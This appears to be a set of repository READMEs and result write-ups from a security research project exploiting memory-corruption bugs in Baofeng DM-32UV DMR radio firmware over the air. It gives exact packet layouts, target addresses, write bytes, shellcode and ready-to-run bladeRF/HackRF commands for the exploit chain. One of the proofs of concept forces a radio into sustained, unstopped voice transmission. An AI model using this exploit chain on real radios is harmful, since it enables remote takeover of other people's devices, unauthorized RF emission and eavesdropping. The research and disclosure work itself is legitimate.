- `shellcode.S` — a 6-byte assembled CK803 payload (`movi r1,0x5c; st.w r1,(r0,0); rts`) used by the
  ret2shellcode demo. **Assembled, not hand-encoded** — the opcodes are exactly what the toolchain emits.

Debug facilities (in `bsp/`): `fault.S` + `BSP_FaultReport` = a crash-capture oracle (any CPU fault
reports EPC = the value that landed on the saved return address, then spins — the stock's `br .` lockup);
`app.c` `Pwned()`/`Pwned2()` = ret2func targets proving control-flow hijack.

The crash oracle depends on a QEMU accuracy fix (`qemu_patches/`): the CSKY target now implements
`do_transaction_failed`, so a wild instruction fetch to unmapped memory raises the access-error exception
(vec 2) exactly like real CK803 — the oracle then reports `EPC` = the wild PC (e.g. `0x5b5a5958`).

<a id="doc-qemu-1to1-src-dmr-readme-md--interactive-command-channel-dbglinkc--hostdbglinkpy"></a>
##### Interactive command channel (`dbglink.c` + `../../host/dbglink.py`)
`dbglink.c` is a request-driven command channel over the BSP UART — the µC/OS-III analogue of the stock
instrumented-testbed's debuglink (cmd 0x25). An external host (`host/dbglink.py`) drives the bugs
**interactively** instead of the scripted `AppAttackTask`: inject RX frames, fire either bug, peek/poke
memory, read the crash record / TX capture / reassembler state. This is the "same debug facilities we use
now", re-homed on the native RTOS so the exploit can be tooled close to its real environment.

Build + run the interactive image, then drive it:
```sh
make run-dbglink                 # builds DBGLINK=1, boots QEMU, UART on tcp://127.0.0.1:7420
python3 host/dbglink.py ping
python3 host/dbglink.py reasm-state
python3 host/dbglink.py exploit  # full bug#2 (self-hijack -> arb-write) + bug#1 (-> hard lock) walkthrough
```
The channel is full-duplex over one serial line, exactly like the digirig on the real radio — on a
real-radio port, `host/dbglink.py` points at the radio's serial port instead of the QEMU TCP chardev,
with the firmware side unchanged. Protocol: `A5 5A CMD LEN(2) PAYLOAD CKSUM` (request) / `5A A5 CMD STATUS
LEN(2) PAYLOAD CKSUM` (response); the host scans for the `5A A5` magic and prints interleaved firmware
log lines (boot banner, crash oracle) as `fw| …`.

<a id="doc-qemu-1to1-src-dmr-readme-md--firing-the-bugs-see-appc-appattacktask"></a>
#### Firing the bugs (see `app.c` `AppAttackTask`)
- **bug#1 (control-flow hijack):** inject an `RX_APRS` record longer than the buffer→r15 distance (~96 in
  the testbed since the record-array model grew the frame; 116 on the stock). Spray the chosen PC across the overflow region → `addAprsRecord` returns
  into it. The demo sprays `&Pwned` → `Pwned()` runs and keys the (shimmed) TX.
- **bug#2 (arbitrary write):** inject enough `RX_DMR_LC` fragments (burst 7/8/10) that the uncapped
  `counter` marches past the 810-byte buffer and overwrites itself; after that the counter is
  attacker-controlled and the next write targets `buffer + counter` = anywhere. The demo lands `0xdeadbeef`
  in the counter.
- **bug#2 → ret2func:** use the arbitrary write to overwrite `g_defcb.fn` with `&Pwned2`; the drain task
  calls it (control-flow hijack, no overflow) and it keys the shimmed TX.
- **bug#2 → ret2shellcode (full ACRE):** use the arbitrary write TWICE — first to plant the 6-byte
  `shellcode.S` payload into an executable RAM scratch buffer, then to repoint `g_defcb.fn` at that buffer.
  The drain executes attacker-delivered code (confirmed: it writes `0x5c` to a marker word). This is the
  no-NX property (nommu → all RAM executable, proven by `AppExecProbe`) weaponized — mirrors the stock's
  `lc_shellcode.py` (plant at a scratch address + overwrite a fn-ptr).

<a id="doc-qemu-1to1-src-dmr-readme-md--porting-to-the-real-radio-intent-same-harness-same-debug-native-environment"></a>
#### Porting to the real radio (intent: same harness, same debug, native environment)
Reusable as-is: the µC/OS-III core + C-SKY port, the parsers, the exploit logic, the crash-capture oracle.
To run on the DM-32 hardware:
1. **BSP**: replace the QEMU `-M dm32` BSP with the real peripheral init (clocks, FD6818 RF transceiver,
   display, keypad, flash). Keep UART0 for the debug channel (the digirig/serial is the oracle output).
2. **RX shim → modem driver**: back `RxShim_Pend()` with the HR-C7000 decoded-frame path so real received
   DMR/APRS frames drive the same `cds` dispatch. For controlled injection without RF, the `dbglink`
   command channel is already that path — `INJECT_APRS` / `INJECT_DMR` push frames straight into the real
   parsers over the serial line (the radio-side analogue of the instrumented-testbed debuglink cmd 0x25).
3. **TX shim → modem driver**: back `TxShim_KeyTx()` with the real LAYER2_TXRX_CTRL key — GATED behind a
   build flag so exploit development never keys a real transmitter unless explicitly enabled.
4. **Flash image**: the build already emits a DH_FLAG-headered flash image (boots on `-M dm32`); for the
   radio it must be packaged/signed per the stock bootloader's expectations (NOT yet done; needs the
   bootloader contract + is a flashing risk — do not flash unattended).
NOTE: running on hardware is a physical/RF action; keep it behind explicit, attended enablement.
```


---

<a id="doc-rfproofs-release-notes-md"></a>
## RFProofs/RELEASE_NOTES.md

<a id="doc-rfproofs-release-notes-md--repository-replacement-bundle"></a>
### Repository replacement bundle

Based on upstream `2073404461a3dbc13177eff922c3131199dbeba7` (2026-12-07). The archive contains every tracked file from that revision plus the `RFProofs` suite. It has repository-root paths, so extraction into an existing checkout overlays the files while preserving that checkout's `.git` directory.

```sh
tar -xzf /path/to/BaoFengMemoryCorruption-full-2073404.tar.gz \
  -C /path/to/BaoFengMemoryCorruption
cd /path/to/BaoFengMemoryCorruption
python3 RFProofs/tools/verify_release.py
git status --short
```

The four measured IQ waveforms are included in the tarball and ignored by Git. `replay.py build all` regenerates them exactly in a source-only checkout. Raw HackRF receive IQ is a separate evidence archive; the compact logs, figures, discriminator/audio files, and AMBE records are included here.

Validation: six packet-geometry tests passed; all four generated stage/resident binaries matched the captured candidates; all four waveforms regenerated to their recorded hashes; the CPS client's help and RF sender's no-transmit dry run passed; the published dbg2 image reconstructed the documented stock hashes. Hardware results and their limits are in [README.md](RFProofs/README.md). No service restart or firmware flash is needed to use these scripts. A fresh physical radio boot is required before each demonstration.


---

<a id="doc-rfproofs-cps-readme-md"></a>
## RFProofs/cps/README.md

<a id="doc-rfproofs-cps-readme-md--standalone-cps-observer"></a>
### Standalone CPS observer

`cps_client.py` uses only the Python standard library on macOS/Linux. It opens 115200 8N1 with RTS/DTR deasserted; the bench Digirig's RTS line keys PTT.

```sh
python3 RFProofs/cps/cps_client.py ports
python3 RFProofs/cps/cps_client.py query --port /dev/cu.usbserial-2120 --expect flag
```

The successful reply is `06 52 43 45 46 4c 41 47` (`\x06RCEFLAG`); ordinary stock returns `06 44 50 35 37 30 55 56` (`\x06DP570UV`). Query exits 0 for the exact expected flag. `reset`, `watch`, and passive `listen` are also available; run `--help`.

Start an RF attempt from a physical reboot, keep serial clients closed during reception, inspect the LCD/TX behavior first, and query CPS last. The stock PSEARCH session timeout can reboot the radio and erase the RAM payload. See [the four-PoC instructions](RFProofs/README.md).


---

<a id="doc-rfproofs-fixtures-readme-md"></a>
## RFProofs/fixtures/README.md

<a id="doc-rfproofs-fixtures-readme-md--generic-qemu-data-chip"></a>
### Generic QEMU data chip

`generic_datachip.bin` is the 16 MiB generic, factory-default SPI-NOR fixture used by the recorded QEMU runs. It was produced through the stock factory-default writer in QEMU; it is not a physical radio dump and contains no per-unit calibration or identity. It is data-chip state, not executable firmware.

SHA-256: `487b33f8940813d265db5b2db15dc5fe99c5cabaa5dadbb4de9b4c3f2788f2f2`.


---

<a id="doc-rfproofs-tools-hardware-result-md"></a>
## RFProofs/tools/HARDWARE_RESULT.md

<a id="doc-rfproofs-tools-hardware-result-md--real-rf-to-cps-flag-result"></a>
### Real RF-to-CPS-flag result

The attached DM-32UV running stock `.032` plus dbg2 build `c5e2572a` executed the payload through its real RF receiver on December 4, 2026 (December 5 UTC). Two fresh-boot trials succeeded with the same IQ file. No debugger POKE, WRITEW, CALL, register change, parser patch, or hook staging was used. RESET and QUIET were lifecycle/UART operations; all exploit-state inspection was read-only. No firmware was flashed.

The first success is `RFProofs/evidence/hardware/trial-08/`: boot count 13, preflight clean, one bladeRF transmission, postflight resident SHA-256 `816ebe51f9f3e019cdb0a222071b8b3ce70decba2e378c1f6bdcef21810a6b8b`, idle hook `0x43000`, CPS TX hook `0x43080`, and idle execution counter 169850. `cps.json` records request `50534541524348` (`PSEARCH`) and reply `06524345464c4147` (ACK + `RCEFLAG`). The second success is `RFProofs/evidence/hardware/demo-09/result.json`: boot count 15, one transmission, CPS was the first post-transmission observation, and the same reply was received.

The exact decoded frames also pass the stock and stock+dbg2 QEMU tests: `RFProofs/evidence/portable/hardware_exact_stock.json` and `hardware_exact_dbg2.json`. These execute the complete original header/block handlers, restore the CPU context, let the real scheduler call the idle hook, and query the real emulated UART. Physical pristine-stock reception was subsequently proven twice on the swapped-in radio; see `STOCK_RESULT.md`. The common stock instructions and hook are unchanged by dbg2.

<a id="doc-rfproofs-tools-hardware-result-md--the-working-packet"></a>
#### The working packet

Use `RFProofs/evidence/hardware/trial-07/plan.json` and its adjacent `tx.sc16q11`. The earlier instrumented trial 07 lost blocks; trial 08 and demo 09 replayed this exact IQ without serial polling and succeeded.

| Parameter | Value |
|---|---|
| RF | 145.525 MHz, channel 8, CC1, private destination 123 |
| Source / send sequence | 1234567 / 0 |
| bladeRF | TX1, serial `a0384546e95d4b5388979e6fff88287c`, gain 45 |
| Host IQ | sc16q11, amplitude 0.9, 2,001,600 samples/s, 8.94 seconds |
| Modulation | Existing repo's C4FM RRC α=0.2, +1750 Hz offset, MS sync, 156-symbol gaps |
| Acquisition | 64 harmless rate-1/2 data bursts before the real header |
| Message | One F=1 header, exactly 83 blocks, no selective retries |
| Redirect | Block 81 sets `0x63c4`; block 82 writes `40c00300000000000000` at `0x423fc` |
| Frame SHA-256 | `c71fae2f8f9af863a8be7b47945be798fb867885d2adadbfa10372d7fd39ffbf` |
| IQ SHA-256 | `831aa64dc979e5ae0b965e89297a8d61de7d175430b9d751b37151f8c6008db2` |

The installer is ordinary received data at `0x3c040`. It copies the resident code to `0x43000`, installs the CPS wrapper, and arms the common µC/OS-III idle callback last. The resident toggles the red/green GPIO phase using the OS tick, returns normally, and replaces only the exact stock eight-byte identification response. The CPS response is the demonstrated physical execution oracle; no camera observation of the LEDs is claimed.

A self-completing packet normally appends CRC bytes beyond a requested pointer write. `packet_lab.py` now solves four unused prefix bytes at content offset 760 over GF(2), making the required CRC equal the chosen final four tail bytes. This gives a valid complete message while preserving all six bytes adjacent to the idle pointer. The implementation checks the actual CRC and exact redirected footprint. `portable_payload.py` now defaults to the successful complete packet, 64 acquisition bursts, source 1234567, sequence 0, and amplitude 0.9.

<a id="doc-rfproofs-tools-hardware-result-md--run-the-same-demo"></a>
#### Run the same demo

Extract this archive into the pinned upstream checkout (`2f49dba866b568e95485b25e8e6c6a8153685d74`). Python dependencies are `numpy`, `bitarray`, and `pyserial`. The attached radio's port was `/dev/cu.usbserial-2120`; the code opens it with RTS/DTR low.

The locally built CLI is `bladerf-host/build/output/bladeRF-cli`. `bootstrap_bladerf.sh` rebuilds official release 2025.10 at commit `fcf9423325ae49f5fdd2e5b52ab68bfc2576ad47`, fetches the official xA9 FPGA 0.16.0 image, and checks SHA-256 `3004467110e2b2790c8f6128f998c2149905a88eed91a87f11af3db524d60c65`. The attached device is an xA9; loading was volatile, without writing its FPGA flash.

```sh
bash RFProofs/tools/bootstrap_bladerf.sh
bladerf-host/build/output/bladeRF-cli \
  -d '*:serial=a0384546e95d4b5388979e6fff88287c' \
  -l RFProofs/evidence/hardware/fpga/hostedxA9.rbf -e 'version; info'
python3 RFProofs/tools/hardware_demo.py \
  RFProofs/evidence/hardware/trial-07/plan.json \
  --port /dev/cu.usbserial-2120 \
  --bladerf-cli "$PWD/bladerf-host/build/output/bladeRF-cli" \
  --device '*:serial=a0384546e95d4b5388979e6fff88287c' \
  --frequency 145525000 --gain 45 --out RFProofs/evidence/my-demo
```

`hardware_demo.py` refuses an existing result directory. It resets dbg2, verifies the empty hook/resident state, sends the IQ once, releases dbg2 UART ownership, then sends `PSEARCH`. It writes `result.json` and `tx.jsonl`; success requires the exact eight-byte flag. For pristine stock, physically power-cycle first and add `--stock`; this omits all dbg2 operations. Do not run another CPS/debug client during the transmission.

To regenerate the same packet:

```sh
python3 RFProofs/tools/portable_payload.py --dst 123 \
  --iq sc16q11 --out RFProofs/evidence/my-packet
python3 -m unittest RFProofs/tools/test_packet_lab.py
```

The original truncated construction is still available with `--mode truncated --warmup-blocks 0`. It is retained for comparison, not the preferred demo.

<a id="doc-rfproofs-tools-hardware-result-md--what-the-failed-trials-taught-us"></a>
#### What the failed trials taught us

| Trial | Observation | Consequence |
|---|---|---|
| 01–02 | Single initial header; no active reassembly; stock CPS reply | Payload logic was not reached |
| 03 | Selective retries delivered the exact installer, but offset ended at ordinary `0x33e`; hook stayed zero | More retries did not preserve the redirect |
| 04–05 | Complete message, one or twelve initial headers; no hook | Completion alone did not solve initial acquisition |
| Trace 05 | No header/state/counter changes during the short header train | Established a real pre-parser delivery failure |
| 06 | 96 headers; F=1 accepted, then session expired after 17 data blocks | Header repetition consumed the receive-session time window |
| 07 | Acquisition data before header; sequence reached 83, but contiguous count was 780 | Five bursts were lost while dbg2 was being polled |
| 08 and demo 09 | Same waveform, no serial traffic during RX | Exact resident code executed and CPS returned the flag |

The polling explanation is supported by the same-waveform A/B result and dbg2's documented interrupt-masked UART transmission. The trace is an observation tool with timing cost, not a transparent probe. `receiver_trace.py` installs only dbg2 watch metadata, records genuine changes and RSSI RAM, then clears its watches. It is useful for finding a failed stage, but should not be used during the final reliability demonstration.

<a id="doc-rfproofs-tools-hardware-result-md--scope-of-the-result-and-next-radio-work"></a>
#### Scope of the result and next radio work

This closes the real stock+dbg2 RX-to-payload-to-CPS-flag chain. A second waveform reaches the stock screen renderer, and the owner confirmed PWNED on the physical LCD; see `SCREEN_RESULT.md`. The owner has also confirmed a bounded normal PTT transition and return to RX on pristine stock; see `TX_RESULT.md`. Independent HackRF capture now confirms the RF emission and release; microphone audio remains separate work. The earlier review in `README.md` explains the separate APRS return-address issue and the remaining RF reachability gap. `PORTABLE_PAYLOAD.md` documents the common hook, installer, and original QEMU work.

The pristine-stock check is complete: the same IQ and `hardware_demo.py --stock-reset` succeeded twice without dbg2. For TX work, capture a physical PTT-down/held/up baseline with `observe.py tx`, then drive the normal firmware task/event transition from a task-context payload. For screen work, trace the actual received-contact draw call and its string source during a new DMR reception. The CPS flag now gives both investigations an independent execution check.


---

<a id="doc-rfproofs-tools-hotmike-result-md"></a>
## RFProofs/tools/HOTMIKE_RESULT.md

<a id="doc-rfproofs-tools-hotmike-result-md--fourth-poc-sustained-rx-to-microphone-tx"></a>
### Fourth PoC: sustained RX-to-microphone TX

**The clean hardware trial succeeded on pristine stock `.032`.** After the owner confirmed a fresh boot on digital channel 8, one transmission of `RFProofs/evidence/hotmike/rf-candidate-02/tx.sc16q11` caused sustained on-channel DMR voice transmission. The owner reported hearing it transmit without stopping and then chose to power the radio off. Independent HackRF IQ and decoded AMBE audio establish the result without a CPS command, debugger write, or firmware change.

The candidate uses the same complete 83-block reassembly exploit as the proven bounded TX payload. It posts stock PTT press once, omits the programmed release, and refreshes the stock transmit-timeout counters while its idle resident runs. A physical reboot removes the RAM payload.

<a id="doc-rfproofs-tools-hotmike-result-md--clean-physical-result"></a>
#### Clean physical result

`RFProofs/evidence/hotmike/hackrf-clean-02` contains the original 60-second capture, transmitter log, receiver log, RF plot, and owner's observation. The bladeRF command ended at capture time 14.286848 s. A separate return signal was detected from 14.952448 s through 59.983872 s, the last analyzed samples: at least **45.03 seconds of sustained return RF**, with no observed release before recording ended. HackRF reported zero overruns; the sample analysis found no clipping. The 960,000,000-byte raw IQ SHA-256 is `5608cc7742e30fc97e426657e5e276ec79e0ef8e0dbfadac6c1d80efa0c431e5`. Times use capture-file sample counts and include USB/file-buffering uncertainty.

`audio-clean-02` contains the discriminator WAV, DSD-FME log, AMBE file, original decoded PCM, amplified listening WAV/MP3, and audio spectrogram. DSD-FME recovered **44.88 seconds at 8 kHz**, identifying simplex DMR, color code 1, source 123, destination 1. It reported 11 audio errors, zero header errors, and zero irrecoverable header errors. The original PCM peak is 16934 and RMS is 906.47; the listening copy uses gain 3.545. The capture contains strongly changing audio while the owner's background source was playing. An infinite duration cannot be measured; the observed claim is sustained TX through the full recording and until the owner's intervention.

The first no-release candidate, `rf-candidate-01`, passed QEMU but was transmitted after the prior bounded payload without a fresh boot. `hackrf-01` captured 45 seconds with no post-replay RF signal and DSD-FME decoded no voice. This failed trial is retained. `qemu_tx_redelivery.py` subsequently demonstrated that the complete decoded-frame receiver can install candidate 01 after the bounded payload; duplicate rejection is therefore not established as the cause. The precise physical failure remains unresolved.

<a id="doc-rfproofs-tools-hotmike-result-md--supporting-earlier-evidence"></a>
#### Supporting earlier evidence

The earlier bounded physical TX recording is valid DMR voice, not merely a carrier. `prior-pivot-audio/dsd.log` identifies simplex DMR, color code 1, source 123, destination 1, and voice frames. DSD-FME produced 2.52 seconds of 8 kHz speech PCM and an AMBE file. `decoded.wav` is the unmodified decoder output; `decoded-listen.wav` is a mono listening copy with recorded gain. This older clip is quiet and does not establish that the newly supplied background music was captured.

Both `qemu-stock-02/result.json` and `qemu-dbg2-02/result.json` pass: the genuine `keys` task enters the stock press handler, the resident bytes match, and the release consumer is not reached during the observation. The emulator uses a generic data chip and is not a physical microphone or PA measurement.

<a id="doc-rfproofs-tools-hotmike-result-md--sustained-mechanism"></a>
#### Sustained mechanism

The common idle hook is `0x423fc`, the resident is `0x43000`, and the event post uses `0x0300c494`, group `0x3a270`, bit `0x08`. Unlike the bounded payload, hotmike never posts bit `0x10`. Stock `.032` countdown code at `0x03054cd4` reads its state pointer from `0x03054ddc`, whose value is `0x3ea34`. Byte `+0` counts 100-Hz ticks and halfword `+2` counts elapsed seconds. Hotmike clears those two counters on each idle invocation, preserving the timeout limit and adjacent flags. This mapping was checked against the actual `.032` binary and the emitted instructions were disassembled. Other stock conditions, a manual release, power loss, or a reset can still end TX.

| Candidate 02 artifact | SHA-256 |
|---|---|
| Stage | `43a8da2cb17a43764c25a2388d5ec2dd02fda3edc1afad28da576535d0f28125` |
| Resident | `82278a2f57c43f1c281925e9b25208ce071c6fb1b45ce7e5a3ac002a631e32c8` |
| RF waveform | `3034f262557ee3199bafa3fec6b15b0c726963ec6376436a8267418bb7f86fe7` |

<a id="doc-rfproofs-tools-hotmike-result-md--replay-and-decode"></a>
#### Replay and decode

Start from a physical reboot of the same stock `.032` radio on digital channel 8. Keep CPS clients closed. The waveform uses 145.525 MHz, CC1, slot 1, private destination 123, and the established bladeRF TX1 settings.

```sh
python3 RFProofs/tools/manual_hotmike.py --out RFProofs/evidence/my-hotmike --fire
```

For one independent recording and replay instead:

```sh
python3 RFProofs/tools/hackrf_tx_capture.py \
  --plan RFProofs/evidence/hotmike/rf-candidate-02/plan.json \
  --seconds 60 --out RFProofs/evidence/my-hotmike-capture
python3 RFProofs/tools/plot_hackrf_tx.py RFProofs/evidence/my-hotmike-capture
bash RFProofs/tools/bootstrap_dsd.sh
python3 RFProofs/tools/decode_dmr.py RFProofs/evidence/my-hotmike-capture \
  --start 14.2 --end 60 --out RFProofs/evidence/my-hotmike-audio
python3 RFProofs/tools/plot_dmr_audio.py RFProofs/evidence/my-hotmike-audio
```

Choose the decode interval from the RF plot if timing differs. Python needs NumPy, SciPy, and Matplotlib; Docker builds the pinned upstream DSD-FME and mbelib revisions. The receive path is signed-int8 HackRF IQ → channel selection → FM discriminator → 48 kHz WAV → DSD-FME DMR/AMBE → 8 kHz speech WAV. `fm-listen.wav` is only discriminator audio, not decoded DMR speech. Raw IQ, decoder log, AMBE records, original PCM, listening copy, and plots preserve the distinction.


---

<a id="doc-rfproofs-tools-portable-payload-md"></a>
## RFProofs/tools/PORTABLE_PAYLOAD.md

<a id="doc-rfproofs-tools-portable-payload-md--a-common-stock--stockdbg2-execution-payload"></a>
### A common stock / stock+dbg2 execution payload

Tested on December 4, 2026 against BaoFengMemoryCorruption commit `2f49dba866b568e95485b25e8e6c6a8153685d74`. This extends the independent review in `RFProofs/tools/README.md`.

The payload runs on both actual `.032` firmware images in QEMU and has now executed through real RF reception on the attached stock+dbg2 radio. It installs a returning red/green LED routine and a stock-CPS response hook. A normal `PSEARCH` receives `06 52 43 45 46 4c 41 47` — ACK followed by `RCEFLAG`. The payload survives an actual dbg2 INFO/QUIET exchange. See `HARDWARE_RESULT.md` for the hardware-tested self-completing packet, the acquisition fix, and the one-command demo. The original truncated-packet experiments below remain useful historical evidence.

<a id="doc-rfproofs-tools-portable-payload-md--stock-image-check"></a>
#### Stock-image check

The pristine full image is reconstructed from the published dbg2 image and required to match SHA-256 `df224c5ec2e3fb7be294b98a1e06e71b82974bd07be3c9388f307c219c74e868`; the app-region hash is `1f862f423196295dad0bf441e5625af40209528a5f2b8a96daab7b998794c1dc`. `prepare_qemu.py` separately produces emulator boot images. It changes the documented hardware-binding/authentication sites needed for emulation; it does not change the vulnerable parser, its bounds, or its consumers. Never flash the files named `QEMU_ONLY_DO_NOT_FLASH_*`.

| Test | Stock | Stock+dbg2 |
|---|---|---|
| Complete stock decoded-header and block handlers | Pass | Pass |
| All 83 received block sequence values advance correctly | Pass | Pass |
| Resident bytes match the generated payload | Pass | Pass |
| Natural idle-hook execution; red and green GPIO phases | Pass | Pass |
| Second delivery before CPS probing | Pass | Pass |
| CPS returns ACK + `RCEFLAG` | Pass | Pass |
| dbg2 INFO, postflight inspection, QUIET; tick hook retained | N/A | Pass |

Final evidence: `RFProofs/evidence/portable/release_stock.json` and `release_dbg2.json`. The QEMU image hashes in those reports are `c72259f7ea6250333dee943bc8c4cd2516856f25517fbc318002c1e81b240e7f` and `7b724e014491648cf3d87e00a53af7b96448bb89e33f357be594af827c779b22` respectively. The pinned emulator includes the small access-error correction documented in the earlier review.

<a id="doc-rfproofs-tools-portable-payload-md--what-the-test-actually-executes"></a>
#### What the test actually executes

`qemu_portable.py --receiver` boots the real scheduler, supplies each decoded 12-byte frame in the modeled modem RX buffer at `0x160004b0`, and calls the complete stock header handler at `0x030249d4` followed by the complete rate-1/2 block handler at `0x03024fd8`. It executes the actual CRC, sequence, copy, counter-reload and return instructions. It does not stub `memcpy`, rewrite parser code, or manually force the confirmed-message fields.

The boot has no user codeplug, so its configured DMR ID is zero. The harness temporarily sets the ordinary in-RAM own-ID field at `0x33a64` to the packet destination, supplies matching received color-code metadata, and restores the original ID afterward. The first attempt without that configuration was rejected by the genuine destination filter; see `stock_receiver.json`. The physical modem, BPTC/FEC decoding, timeslot acceptance, interrupt delivery and real scheduling between bursts are outside this harness. These are the remaining OTA boundary, rather than evidence that the callback itself is theoretical.

The harness restores the interrupted CPU register context and lets the live scheduler invoke the installed hook. It then talks to the stock CPS task through QEMU's actual UART socket. The final dbg2 test also uses the same `portable_check.inspect()` and `cps_flag.query()` functions intended for the radios.

<a id="doc-rfproofs-tools-portable-payload-md--payload-and-hook-layout"></a>
#### Payload and hook layout

| Address | Meaning |
|---|---|
| `0x106cc` | Genuine stock idle-hook caller |
| `0x423fc` | `OS_AppIdleTaskHookPtr`; initially zero in both images |
| `0x42400` | Stat-hook pointer; initially zero |
| `0x423ec` | Tick-hook pointer; owned by dbg2 on the debug image |
| `0x42754` | Located task-switch hook; unused by this payload |
| `0x3c040` | Temporary installer in ordinary reassembly bytes |
| `0x43000` | Resident LED routine |
| `0x43080` | Resident CPS transmit wrapper |
| `0x43100` | Eight-byte ACK + `RCEFLAG` response |
| `0x43200` | Idle execution counter |
| `0x43204` | Verified original CPS transmitter, `0x0302b2e8` |
| `0x43208` | Number of replaced CPS responses |
| `0x18000a88` | Stock CPS transmit callback slot |

The 146-byte installer clears its temporary idle hook, copies the 264-byte resident image with stock `memcpy(0x2b338)`, initializes its state, installs the CPS wrapper, and arms the resident idle callback last. The LED routine preserves the other GPIO bits and returns. It derives phase from `OSTickCtr` at `0x42408`; using idle-call count makes blinking far too fast. The CPS wrapper replaces only an exact eight-byte `06 DP570UV` response, then tail-calls the original transmitter. All other responses pass through unchanged. The verified original transmitter is fixed in this build so repeated installation cannot create a recursive callback chain.

The final staged SHA-256 is `75269b0e3c4d67a8f505e90f07d4f935d8c715697d6b6f72dad7c681e43cd8b4`; resident SHA-256 is `816ebe51f9f3e019cdb0a222071b8b3ce70decba2e378c1f6bdcef21810a6b8b`. The emitter in `portable_payload.py` contains the exact instruction encodings; the archive includes independently generated Capstone disassemblies of the installer, LED routine, and CPS wrapper. No cross-assembler is needed to regenerate it.

The packet declares 127 confirmed blocks and sends blocks 0 through 82. Block 81 writes counter value `0x63c4`; after the stock counter reload/add, block 82 writes exactly `40 c0 03 00 00 00 00 00 00 00` at `0x423fc`. The six trailing bytes must be zero: they preserve the null stat hook and the next two bytes. `portable_check.py --expect pre` checks the entire ten-byte window. This uses a deliberately incomplete message to avoid a CRC/padding block corrupting neighboring kernel data. It can leave the stock reassembly session incomplete, so begin each independent hardware trial from a fresh boot. Code is moved out of the transient reassembly buffer before later traffic can overwrite it.

<a id="doc-rfproofs-tools-portable-payload-md--reproduce-the-release-check"></a>
#### Reproduce the release check

Extract the archive into a checkout of the pinned upstream commit, preserving `RFProofs/tools/` and `RFProofs/evidence/`. Install Python packages `numpy`, `bitarray`, and `pyserial`. Then:

```sh
bash RFProofs/tools/bootstrap_qemu.sh
python3 RFProofs/tools/prepare_qemu.py --out RFProofs/evidence/images
python3 RFProofs/tools/test_packet_lab.py
python3 RFProofs/tools/qemu_portable.py \
  --image RFProofs/evidence/images/QEMU_ONLY_DO_NOT_FLASH_stock.bin \
  --receiver --repeat --out RFProofs/evidence/my-stock.json
python3 RFProofs/tools/qemu_portable.py \
  --image RFProofs/evidence/images/QEMU_ONLY_DO_NOT_FLASH_dbg2.bin \
  --receiver --dbg2 --repeat --out RFProofs/evidence/my-dbg2.json
```

`prepare_qemu.py` requires a new output directory. dbg2's initial UART acquisition can still need retries because stock's receive ISR competes for the first request. A debugger timeout is recorded separately from a payload or CPS failure. The older `hook_lab.py` can independently measure natural firing of idle, stat, or switch hooks.

<a id="doc-rfproofs-tools-portable-payload-md--first-real-radio-trial"></a>
#### First real-radio trial

Use the exact `.032` build first. On stock+dbg2, establish an ordinary DMR receive and run the preflight before transmitting. Use the radio's actual private-call DMR ID, source ID, color code, channel, slot and the already working SDR path. The bundled reference IQ targets ID 123, CC1, source 5551212; regenerate it if any of those differ.

```sh
python3 RFProofs/tools/portable_check.py --port "$RADIO_A" \
  --expect pre --out trials/pre.json
python3 RFProofs/tools/portable_payload.py --dst "$RADIO_ID" \
  --src 5551212 --cc 1 --seq 1 --iq cs8 --out trials/portable-01
python3 RFProofs/tools/send_iq.py trials/portable-01/plan.json \
  --radio hackrf --device "$HACKRF_SERIAL" \
  --frequency "$FREQUENCY_HZ" --gain "$TX_GAIN" --reps 1 \
  --log trials/portable-01.tx.jsonl --fire
python3 RFProofs/tools/portable_check.py --port "$RADIO_A" \
  --expect post --out trials/post.json
python3 RFProofs/tools/cps_flag.py --port "$RADIO_A" \
  --dbg2-quiet 3000 --out trials/cps.json
```

For bladeRF, generate `--iq sc16q11` and select `--radio bladerf --device "$BLADERF_DEVICE"`. The sender verifies the IQ hash and defaults to a dry run unless `--fire` is present. The reference signed-8-bit IQ is 5.1 seconds at 2,001,600 samples/s. Its SHA-256 is `c8c832f86c1f4f1604bceec7775ab96322ae1f85586edf1a8fe21fb5ac38b3fe`.

On clean stock, omit the dbg2 pre/postflight and `--dbg2-quiet` steps. Send the packet once after fresh boot, watch the LED, then run `cps_flag.py --port "$RADIO_B" --out trials/stock-cps.json`. A clean success is `result: executed` with reply hex `06524345464c4147`. An ordinary `0644503537305556` reply means the stock CPS task is alive but the resident replacement did not execute. Silence is ambiguous. Keep `PSEARCH` out of the pre-receive liveness loop: it changes stock CPS/UI state. A power cycle removes these RAM-only hooks.

On the debug radio, distinguish delivery, execution and observation: a wrong `idle_window` is a footprint/layout mismatch; a correct packet write with no increasing counter is an execution/consumer problem; a correct resident hash and counter with no CPS flag is a serial ownership or response-path problem. Capture the reassembler counter and the exact bytes at `0x423fc`, `0x43000`, and `0x18000a88` before changing the payload again.

<a id="doc-rfproofs-tools-portable-payload-md--second-poc-and-tx-follow-up"></a>
#### Second PoC and TX follow-up

The LCD PoC is complete: `screen_payload.py` schedules the stock text renderer through its deferred-callback consumer, and the owner confirmed PWNED on the physical display. See `SCREEN_RESULT.md` for the separate waveform, draw-gated CPS flag and transmit-only workflow. The owner has also confirmed the bounded stock PTT transition and return to RX described in `TX_RESULT.md`; microphone-audio proof remains outstanding. The successful common idle hook provides a task-context installer for further work, but that does not establish that arbitrary RF driver calls are legal from the idle task. The existing low-level `txburst` goes through PA sequencing and a mutex-taking ramp; it is not proof of the normal PTT/audio transition. The published home-screen name-buffer experiments also show that successful RAM writes can be ignored or replaced by the real renderer.

Use the existing `observe.py tx` on the debug radio during physical PTT-down/held/PTT-up, then identify the normal task/event transition that produced that trace. Compare modem work mode, Layer-2 TX/RX control, FM PTT, DAC-B, GPIO and independent RF/audio observations. For the receive-contact screen, identify the string at the actual draw call during a new DMR reception before choosing a target. The new LED plus CPS flag gives those investigations an execution oracle that does not depend on that screen path firing.


---

<a id="doc-rfproofs-tools-readme-md"></a>
## RFProofs/tools/README.md

<a id="doc-rfproofs-tools-readme-md--independent-032-reproduction-and-bench-tools"></a>
### Independent .032 reproduction and bench tools

